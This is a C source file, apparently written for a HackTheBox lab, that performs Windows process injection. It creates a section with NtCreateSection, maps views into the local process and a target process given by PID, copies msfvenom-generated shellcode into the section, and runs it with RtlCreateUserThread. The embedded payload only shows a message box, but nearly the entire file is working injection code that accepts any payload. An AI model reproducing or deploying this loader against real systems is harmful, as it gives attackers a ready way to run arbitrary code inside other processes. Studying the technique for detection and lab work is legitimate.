#include <windows.h>
#include <stdio.h>
#include <winternl.h>

// msfvenom -p windows/x64/messagebox TEXT="MapViewOfSection Success" TITLE="HackTheBox Lab" -f c -v shellcode
unsigned char shellcode[] =
"\xfc\x48\x81\xe4\xf0\xff\xff\xff\xe8\xd0\x00\x00\x00\x41"
"\x51\x41\x50\x52\x51\x56\x48\x31\xd2\x65\x48\x8b\x52\x60"
"\x3e\x48\x8b\x52\x18\x3e\x48\x8b\x52\x20\x3e\x48\x8b\x72"
"\x50\x3e\x48\x0f\xb7\x4a\x4a\x4d\x31\xc9\x48\x31\xc0\xac"
"\x3c\x61\x7c\x02\x2c\x20\x41\xc1\xc9\x0d\x41\x01\xc1\xe2"
"\xed\x52\x41\x51\x3e\x48\x8b\x52\x20\x3e\x8b\x42\x3c\x48"
"\x01\xd0\x3e\x8b\x80\x88\x00\x00\x00\x48\x85\xc0\x74\x6f"
"\x48\x01\xd0\x50\x3e\x8b\x48\x18\x3e\x44\x8b\x40\x20\x49"
"\x01\xd0\xe3\x5c\x48\xff\xc9\x3e\x41\x8b\x34\x88\x48\x01"
"\xd6\x4d\x31\xc9\x48\x31\xc0\xac\x41\xc1\xc9\x0d\x41\x01"
"\xc1\x38\xe0\x75\xf1\x3e\x4c\x03\x4c\x24\x08\x45\x39\xd1"
"\x75\xd6\x58\x3e\x44\x8b\x40\x24\x49\x01\xd0\x66\x3e\x41"
"\x8b\x0c\x48\x3e\x44\x8b\x40\x1c\x49\x01\xd0\x3e\x41\x8b"
"\x04\x88\x48\x01\xd0\x41\x58\x41\x58\x5e\x59\x5a\x41\x58"
"\x41\x59\x41\x5a\x48\x83\xec\x20\x41\x52\xff\xe0\x58\x41"
"\x59\x5a\x3e\x48\x8b\x12\xe9\x49\xff\xff\xff\x5d\x49\xc7"
"\xc1\x00\x00\x00\x00\x3e\x48\x8d\x95\xfe\x00\x00\x00\x3e"
"\x4c\x8d\x85\x17\x01\x00\x00\x48\x31\xc9\x41\xba\x45\x83"
"\x56\x07\xff\xd5\x48\x31\xc9\x41\xba\xf0\xb5\xa2\x56\xff"
"\xd5\x4d\x61\x70\x56\x69\x65\x77\x4f\x66\x53\x65\x63\x74"
"\x69\x6f\x6e\x20\x53\x75\x63\x63\x65\x73\x73\x00\x48\x61"
"\x63\x6b\x54\x68\x65\x42\x6f\x78\x20\x4c\x61\x62\x00";

//Define function pointer types
extern NTSTATUS NTAPI NtCreateSection(OUT PHANDLE hSection, IN ULONG DesiredAccess, IN POBJECT_ATTRIBUTES ObjectAttributes OPTIONAL, IN PLARGE_INTEGER MaximumSize OPTIONAL, IN ULONG PageAttributes, IN ULONG SectionAttributes, IN HANDLE FileHandle OPTIONAL);
extern NTSTATUS NTAPI NtMapViewOfSection(IN HANDLE hSection, IN HANDLE ProcessHandle, IN OUT PVOID* BaseAddress, IN ULONG_PTR ZeroBits, IN SIZE_T CommitSize, IN OUT PLARGE_INTEGER SectionOffset OPTIONAL, IN OUT PSIZE_T ViewSize, IN DWORD InheritDisposition, IN ULONG AllocationType, IN ULONG Win32Protect);
extern NTSTATUS NTAPI RtlCreateUserThread(IN HANDLE ProcessHandle, IN PSECURITY_DESCRIPTOR SecurityDescriptor OPTIONAL, IN BOOLEAN CreateSuspended, IN ULONG StackZeroBits, IN OUT PULONG StackReserved, IN OUT PULONG StackCommit, IN PVOID StartAddress, IN PVOID StartParameter OPTIONAL, OUT PHANDLE ThreadHandle, OUT PCLIENT_ID ClientID);


//Event Timestamp
void timestamp() {

    SYSTEMTIME lt;
    GetLocalTime(&lt);
    printf("Event Timestamp: %02d/%02d/%02d %02d:%02d:%02d\r\n\n", lt.wDay, lt.wMonth, lt.wYear, lt.wHour, lt.wMinute, lt.wSecond);
}

//Main function
int main(int argc, char* argv[]) {

    //Help : Ask for PID 
    if (argc != 2) {
        printf("\nUsage: %s <PID>\n", argv[0]);
        return 1;
    }

    // Store PID in variable
    DWORD targetPid = atoi(argv[1]);
    if (targetPid == 0)
    {
        printf("Error: %d not found.\n", targetPid);
        return 1;
    }

    SIZE_T sizeOfShellcode = sizeof(shellcode);
    LARGE_INTEGER sizeOfSection = { sizeOfShellcode };
    HANDLE hSection = NULL;
    PVOID localViewOfSection = NULL;
    PVOID remoteViewOfSection = NULL;
    DWORD currentPID = GetCurrentProcessId();

    //Print basic information about current and remote process
    printf("\n[!] CallingProcessId : %lu\n", currentPID);
    printf("[!] TargetProcessId  : %lu\n", targetPid);
    printf("\nPress enter to create a section locally. . .\n");
    getchar();

    //Memory section creation using NtCreateSection
    DWORD sectionAccess = SECTION_MAP_READ | SECTION_MAP_WRITE | SECTION_MAP_EXECUTE;
    NtCreateSection(&hSection, sectionAccess, NULL, (PLARGE_INTEGER)&sizeOfSection, PAGE_EXECUTE_READWRITE, SEC_COMMIT, NULL);
    printf("[+] Section is created. Section handle : 0x%X\n", hSection);
    //timestamp();
    printf("\nPress enter to map view of section locally. . .\n");
    getchar();

    //Map View of section in local process
    NtMapViewOfSection(hSection, GetCurrentProcess(), &localViewOfSection, 0, 0, 0, &sizeOfShellcode, 2, 0, PAGE_READWRITE);
    printf("[+] Mapped view of section (local). Address : %p to hold shellcode\n", localViewOfSection);
    //timestamp();
    printf("\nPress enter to map a view of section remotely. . .\n");
    getchar();


    //Open target process using OpenProcess
    HANDLE targetProcessHandle = OpenProcess(PROCESS_ALL_ACCESS, FALSE, targetPid);
    if (targetProcessHandle == INVALID_HANDLE_VALUE) {
        printf("[-] Failed to open remote process. Search for error %d\n", GetLastError());
        exit(-1);
    }
    //Map View of section in remote process
    NtMapViewOfSection(hSection, targetProcessHandle, &remoteViewOfSection, 0, 0, 0, &sizeOfShellcode, 2, 0, PAGE_EXECUTE_READ);
    printf("[+] Mapped view of section (remote). Address : %p to hold shellcode\n", remoteViewOfSection);
    //timestamp();
    printf("\nPress enter to write shellcode to the local view of section. . .\n");
    getchar();

    //Write shellcode in local mapped view --- check in Process hacker -- Local and target process mapped views are automatically synced
    memcpy(localViewOfSection, shellcode, sizeof(shellcode));
    printf("[+] Shellcode is written at local view address: %p\n", localViewOfSection);
    //timestamp();
    printf("\nPress enter to start thread remotely to run it. . .\n");
    getchar();

    //Create thread to execute the shellcode pointed by the mapped view of remote process 
    HANDLE hThread = NULL;
    RtlCreateUserThread(targetProcessHandle, NULL, FALSE, 0, 0, 0, remoteViewOfSection, NULL, &hThread, NULL);
    //timestamp();
    DWORD tid = GetThreadId(hThread);
    printf("[!] Remote thread TID: %lu\n", tid);
    printf("[+] Thread is started to execute code at address 0x%p\n", remoteViewOfSection);
    printf("\nPress enter to exit. . .\n");
    getchar();
    return 0;
}